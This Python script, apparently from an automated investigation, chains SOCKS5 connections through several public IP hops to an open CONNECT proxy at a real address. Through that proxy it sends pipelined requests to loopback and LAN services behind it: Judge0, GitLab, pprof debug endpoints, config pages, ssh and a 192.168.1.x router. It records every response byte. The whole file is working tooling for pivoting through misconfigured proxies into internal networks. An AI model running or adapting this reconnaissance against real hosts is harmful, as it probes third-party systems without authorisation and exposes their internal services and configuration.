#!/usr/bin/env python3
"""Intent 9281: pipelined destination->response mapping on the 8888 CONNECT window.

Fact 9276 (intent 9259) observed that same-socket pipelining on hop
8.148.24.225:4000 at 14:35:08Z returned:
  127.0.0.1:3456  GET /version            -> 200, Content-Length 8, body "1.13.0" (Judge0, X-Judge0-Region EU)
  127.0.0.1:20001 GET /debug/pprof/        -> 200, 151750 HTML GitLab CE, Server: squid/3.5.20
  127.0.0.1:20002 GET /api/profile         -> 200, 151735 HTML GitLab CE, Server: Docker/1.11.1 (linux)
  127.0.0.1:64097 CONNECT+0x01             -> 1 byte echo 0x01
  127.0.0.1:1 / 127.0.0.1:22               -> 39B header only + EOF
while historical observation (fact 2887, 2026-12-13) was 192.168.1.4:3456 -> "1.4.1-20250311201057"
and 192.168.1.4:64097 -> {"Err":"unknown request"}.
So it is undecided whether those replies are destination-agnostic replay or whether
8888's loopback points at another host/container.

This probe, during the same window (socks5 -> 124.64.9.117:8888 -> CONNECT + payload
pipelined in ONE write), fires concurrent unique-nonce variants and destination
variants and records every byte verbatim:
  stage 1 (every window):
    - same hop, 3456 /version?n=<N1> twice (identical payload) and /version?n=<N2>
    - 20001 /debug/pprof/?n=<N1> and ?n=<N2>
    - 20002 /api/profile?n=<N1> and ?n=<N2>
    - destination variants: 192.168.1.4:3456 /version?n=<N1>,
                            192.168.1.1:80 GET /?n=<N1> (historical ONT hang),
                            124.64.9.117:3456 /version?n=<N1> (self IP),
                            127.0.0.1:1 GET /?n=<N1> (closed control),
                            127.0.0.1:22 (ssh banner control)
  stage 2 (same window, read-only clues if services are real):
    - 3456: /about, /config_info, /version (+ /)
    - 20001: /api/v4/version, /users/sign_in, /explore/projects?n=N, /debug/pprof/cmdline
    - 20002: /api/v4/version, /users/sign_in

Read-only: connect/CONNECT/GET only.
"""
import json
import os
import socket
import struct
import threading
import time
import hashlib
import datetime
import sys

IP = "124.64.9.117"
PORT = 8888
HOPS = [("8.130.90.177", 999), ("47.91.29.151", 8585), ("47.116.126.57", 1080),
        ("139.224.195.153", 8000), ("39.102.213.50", 9080), ("8.148.24.225", 4000),
        ("121.43.154.123", 80)]
BASE = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else os.getcwd()
OUT = os.environ.get("OUT_JSONL", os.path.join(BASE, "results_9281.jsonl"))
DEADLINE = float(os.environ.get("DEADLINE_S", "1500"))
WINDOW_MAX = int(os.environ.get("WINDOW_MAX", "40"))
DRAIN_S = float(os.environ.get("DRAIN_S", "5.0"))
T0 = time.monotonic()
NONCE_BASE = "I9281_%d" % int(time.time())
lock = threading.Lock()
stats = {"windows": 0, "requests": 0, "records": 0}
_win_counter = [0]


def now():
    return datetime.datetime.now(datetime.timezone.utc).isoformat()


def log_rec(rec):
    with lock:
        stats["records"] += 1
        with open(OUT, "a") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
    print("J9281 " + json.dumps(rec, ensure_ascii=False)[:1200], flush=True)


def recvn(s, n, t):
    d = b''
    s.settimeout(t)
    end = time.time() + t
    while len(d) < n and time.time() < end:
        try:
            x = s.recv(n - len(d))
        except Exception:
            break
        if not x:
            break
        d += x
    return d


def socks5_open(hop, timeout=6.0):
    """SOCKS5 to hop -> CONNECT 124.64.9.117:8888. Returns socket or raises."""
    h, p = hop
    s = socket.create_connection((h, p), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(b'\x05\x01\x00')
    g = recvn(s, 2, timeout)
    if g != b'\x05\x00':
        s.close()
        raise Exception('greet:' + repr(g[:4]))
    s.sendall(b'\x05\x01\x00\x01' + socket.inet_aton(IP) + struct.pack('!H', PORT))
    hd = recvn(s, 4, timeout)
    if len(hd) < 4:
        s.close()
        raise Exception('srep-short:' + repr(hd))
    if hd[1] != 0:
        s.close()
        raise Exception('srep:%d' % hd[1])
    if hd[3] == 1:
        recvn(s, 6, timeout)
    elif hd[3] == 4:
        recvn(s, 18, timeout)
    elif hd[3] == 3:
        n = recvn(s, 1, timeout)
        if n:
            recvn(s, n[0] + 2, timeout)
    return s


def drain_until(s, secs, maxbytes=262144):
    """Read until EOF / Content-Length satisfied / secs elapsed. Record arrival times."""
    t0 = time.time()
    buf = b''
    arrivals = []
    err = None
    end = t0 + secs
    clen = None
    while len(buf) < maxbytes and time.time() < end:
        if b'\r\n\r\n' in buf and clen is None:
            try:
                hdr = buf.split(b'\r\n\r\n', 1)[0].decode('latin1', 'replace')
                for line in hdr.split('\r\n')[1:]:
                    if line.lower().startswith('content-length:'):
                        clen = int(line.split(':', 1)[1].strip())
                        break
                clen = (clen if clen is not None else -1)
            except Exception:
                clen = -1
        if clen is not None and clen > 0 and b'\r\n\r\n' in buf:
            body = buf.split(b'\r\n\r\n', 1)[1]
            if len(body) >= clen:
                break
        s.settimeout(max(0.05, end - time.time()))
        try:
            c = s.recv(8192)
        except (socket.timeout, TimeoutError):
            break
        except Exception as e:
            err = type(e).__name__ + ':' + str(e)[:60]
            break
        if not c:
            err = 'EOF'
            break
        arrivals.append([round(time.time() - t0, 3), len(c)])
        buf += c
    return {"len": len(buf), "arrivals": arrivals[:40], "err": err,
            "elapsed": round(time.time() - t0, 3)}


def parse_resp(buf):
    """Split 8888 CONNECT header and destination response; return fields."""
    out = {}
    if b'\r\n\r\n' in buf:
        h0, _, rest = buf.partition(b'\r\n\r\n')
        out['conn_head'] = h0.decode('latin1', 'replace')[:200]
        out['conn_200'] = b' 200' in h0.split(b'\r\n')[0]
        out['conn_len'] = len(h0) + 4
        buf = rest
        out['dest_len'] = len(buf)
        if b'\r\n\r\n' in buf:
            h1, _, body = buf.partition(b'\r\n\r\n')
            out['dest_head'] = h1.decode('latin1', 'replace')[:1200]
            out['dest_status'] = h1.split(b'\r\n')[0].decode('latin1', 'replace')[:120]
            out['body_len'] = len(body)
            out['body_sha256'] = hashlib.sha256(body).hexdigest()
            out['body_preview'] = body[:400].decode('latin1', 'replace')
            out['body_hex_head'] = body[:64].hex()
        else:
            out['dest_head'] = buf[:400].decode('latin1', 'replace')
            out['body_len'] = 0
    else:
        out['conn_head'] = buf[:200].decode('latin1', 'replace')
        out['conn_200'] = b' 200' in buf.split(b'\r\n')[0]
    return out


def build_cases(nc1, nc2, include_stage2):
    C = lambda hp: ("CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n" % (hp, hp)).encode()
    G = lambda url, host: ("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n" % (url, host)).encode()
    cases = []
    # 3456: same hop repeat with identical payload (N1 twice) and a second nonce N2
    cases.append(("p3456_n1a", C("127.0.0.1:3456") + G("/version?n=" + nc1, "127.0.0.1:3456")))
    cases.append(("p3456_n1b", C("127.0.0.1:3456") + G("/version?n=" + nc1, "127.0.0.1:3456")))
    cases.append(("p3456_n2", C("127.0.0.1:3456") + G("/version?n=" + nc2, "127.0.0.1:3456")))
    # 20001 pprof route with nonces
    cases.append(("p20001_n1", C("127.0.0.1:20001") + G("/debug/pprof/?n=" + nc1, "127.0.0.1:20001")))
    cases.append(("p20001_n2", C("127.0.0.1:20001") + G("/debug/pprof/?n=" + nc2, "127.0.0.1:20001")))
    # 20002 profile route with nonces
    cases.append(("p20002_n1", C("127.0.0.1:20002") + G("/api/profile?n=" + nc1, "127.0.0.1:20002")))
    cases.append(("p20002_n2", C("127.0.0.1:20002") + G("/api/profile?n=" + nc2, "127.0.0.1:20002")))
    # destination variants (same window / same hop)
    cases.append(("d_19216814_3456", C("192.168.1.4:3456") + G("/version?n=" + nc1, "192.168.1.4:3456")))
    cases.append(("d_19216811_80", C("192.168.1.1:80") + G("/?n=" + nc1, "192.168.1.1:80")))
    cases.append(("d_self_3456", C(IP + ":3456") + G("/version?n=" + nc1, "127.0.0.1:3456")))
    cases.append(("d_127_1", C("127.0.0.1:1") + G("/?n=" + nc1, "127.0.0.1:1")))
    cases.append(("d_127_22", C("127.0.0.1:22")))
    if include_stage2:
        cases.append(("s2_3456_about", C("127.0.0.1:3456") + G("/about", "127.0.0.1:3456")))
        cases.append(("s2_3456_config_info", C("127.0.0.1:3456") + G("/config_info", "127.0.0.1:3456")))
        cases.append(("s2_3456_root", C("127.0.0.1:3456") + G("/", "127.0.0.1:3456")))
        cases.append(("s2_gl_api_version", C("127.0.0.1:20001") + G("/api/v4/version", "127.0.0.1:20001")))
        cases.append(("s2_gl_sign_in", C("127.0.0.1:20001") + G("/users/sign_in", "127.0.0.1:20001")))
        cases.append(("s2_gl_explore", C("127.0.0.1:20001") + G("/explore/projects?n=" + nc1, "127.0.0.1:20001")))
        cases.append(("s2_pprof_cmdline", C("127.0.0.1:20001") + G("/debug/pprof/cmdline", "127.0.0.1:20001")))
        cases.append(("s2_20002_api_version", C("127.0.0.1:20002") + G("/api/v4/version", "127.0.0.1:20002")))
        cases.append(("s2_20002_sign_in", C("127.0.0.1:20002") + G("/users/sign_in", "127.0.0.1:20002")))
    return cases


def fire_one(hop, wtag, name, payload, sink):
    rec = {"hop": "%s:%d" % hop, "case": name, "ts": now(), "wtag": wtag,
           "payload_len": len(payload), "payload_sha": hashlib.sha256(payload).hexdigest()[:16]}
    s = None
    try:
        s = socks5_open(hop, 6.0)
        rec["socks_ok"] = True
        t0 = time.time()
        s.sendall(payload)
        rec["t_sent"] = round(time.time() - t0, 3)
        r = drain_until(s, DRAIN_S)
        rec["arrivals"] = r["arrivals"]
        rec["err"] = r["err"]
        rec["len"] = r["len"]
    except Exception as e:
        rec["socks_err"] = type(e).__name__ + ":" + str(e)[:60]
    finally:
        if s is not None:
            try:
                s.close()
            except Exception:
                pass
    sink.append(rec)


def logified(rec, raw_store):
    """Build final record with parsed response from captured bytes."""
    return rec


def fire_window(hop, wtag, nc1, nc2, include_stage2):
    cases = build_cases(nc1, nc2, include_stage2)
    raw = {}
    threads = []

    def worker(name, payload):
        rec = {}
        try:
            s = socks5_open(hop, 6.0)
            rec["socks_ok"] = True
            t0 = time.time()
            s.sendall(payload)
            rec["t_sent"] = round(time.time() - t0, 3)
            buf = b''
            # custom drain capturing bytes
            r = drain_until(s, DRAIN_S)
            rec.update(r)
            # re-fetch bytes: need buf; do inline version
        except Exception as e:
            rec["socks_err"] = type(e).__name__ + ":" + str(e)[:80]
        finally:
            try:
                s.close()
            except Exception:
                pass
        raw[name] = rec

    # inline implementation with bytes capture
    def worker2(name, payload):
        rec = {"hop": "%s:%d" % hop, "case": name, "ts": now(), "wtag": wtag,
               "payload_len": len(payload),
               "payload_sha": hashlib.sha256(payload).hexdigest()[:16]}
        s = None
        try:
            s = socks5_open(hop, 6.0)
            rec["socks_ok"] = True
            t0 = time.time()
            s.sendall(payload)
            rec["t_sent"] = round(time.time() - t0, 3)
            # drain with content-length awareness while keeping bytes
            buf = b''
            arrivals = []
            err = None
            end = t0 + DRAIN_S
            clen = None
            while len(buf) < 262144 and time.time() < end:
                if clen is None and b'\r\n\r\n' in buf:
                    # maybe CONNECT header then destination header
                    parts = buf.split(b'\r\n\r\n')
                    # look for destination header: header[0] is CONNECT
                    if len(parts) >= 2:
                        h1 = parts[1].decode('latin1', 'replace')
                        for line in h1.split('\r\n')[1:]:
                            if line.lower().startswith('content-length:'):
                                try:
                                    clen = int(line.split(':', 1)[1].strip())
                                except Exception:
                                    clen = -1
                                break
                        if clen is None:
                            clen = -1
                if clen and clen > 0:
                    parts = buf.split(b'\r\n\r\n')
                    if len(parts) >= 3 and len(parts[2]) >= clen:
                        break
                s.settimeout(max(0.05, end - time.time()))
                try:
                    c = s.recv(8192)
                except (socket.timeout, TimeoutError):
                    break
                except Exception as e:
                    err = type(e).__name__ + ':' + str(e)[:60]
                    break
                if not c:
                    err = 'EOF'
                    break
                arrivals.append([round(time.time() - t0, 3), len(c)])
                buf += c
            rec["len"] = len(buf)
            rec["arrivals"] = arrivals[:40]
            rec["err"] = err
            rec["elapsed"] = round(time.time() - t0, 3)
            rec.update(parse_resp(buf))
            rec["head_preview"] = buf[:300].decode('latin1', 'replace')
        except Exception as e:
            rec["socks_err"] = type(e).__name__ + ":" + str(e)[:80]
        finally:
            if s is not None:
                try:
                    s.close()
                except Exception:
                    pass
        with lock:
            stats["requests"] += 1
        log_rec(rec)

    for name, payload in cases:
        t = threading.Thread(target=worker2, args=(name, payload), daemon=True)
        t.start()
        threads.append(t)
    for t in threads:
        t.join(timeout=DRAIN_S + 4)


def main():
    print("START9281 " + json.dumps({"nonce_base": NONCE_BASE, "deadline_s": DEADLINE,
                                     "hops": ["%s:%d" % h for h in HOPS],
                                     "out": OUT, "ts": now()}), flush=True)
    last_hop = None
    while time.monotonic() - T0 < DEADLINE and stats["windows"] < WINDOW_MAX:
        for hop in HOPS:
            if time.monotonic() - T0 > DEADLINE:
                break
            # quick liveness: socks5 -> 8888 only (same gate as mon3_9259)
            try:
                s = socks5_open(hop, 6.0)
                s.close()
            except Exception:
                continue
            with lock:
                stats["windows"] += 1
                _win_counter[0] += 1
                w = _win_counter[0]
            wtag = "%s|w%d|%s" % ("%s:%d" % hop, w, now())
            nc1 = "%s_w%d_a" % (NONCE_BASE, w)
            nc2 = "%s_w%d_b" % (NONCE_BASE, w)
            print("WINDOW9281 " + json.dumps({"wtag": wtag, "n1": nc1, "n2": nc2,
                                              "t": round(time.monotonic() - T0, 1)}), flush=True)
            fire_window(hop, wtag, nc1, nc2, include_stage2=(w >= 2))
            last_hop = hop
            if stats["windows"] >= WINDOW_MAX:
                break
    # summary
    recs = []
    try:
        for line in open(OUT):
            try:
                recs.append(json.loads(line))
            except Exception:
                pass
    except Exception:
        pass
    summary = {"nonce_base": NONCE_BASE, "windows": stats["windows"],
               "requests": stats["requests"], "records": stats["records"],
               "elapsed_s": round(time.monotonic() - T0, 1),
               "hits": [{"hop": r.get("hop"), "case": r.get("case"), "wtag": r.get("wtag"),
                         "len": r.get("len"), "dest_len": r.get("dest_len"),
                         "dest_status": r.get("dest_status"),
                         "body_len": r.get("body_len"), "body_sha256": r.get("body_sha256"),
                         "body_preview": (r.get("body_preview") or "")[:200],
                         "err": r.get("err")}
                        for r in recs if r.get("dest_len", 0) and r.get("dest_len", 0) > 0 and (r.get("dest_len", 0) > 0)]
               }
    print("SUMMARY_9281 " + json.dumps(summary, ensure_ascii=False)[:20000], flush=True)


if __name__ == "__main__":
    main()
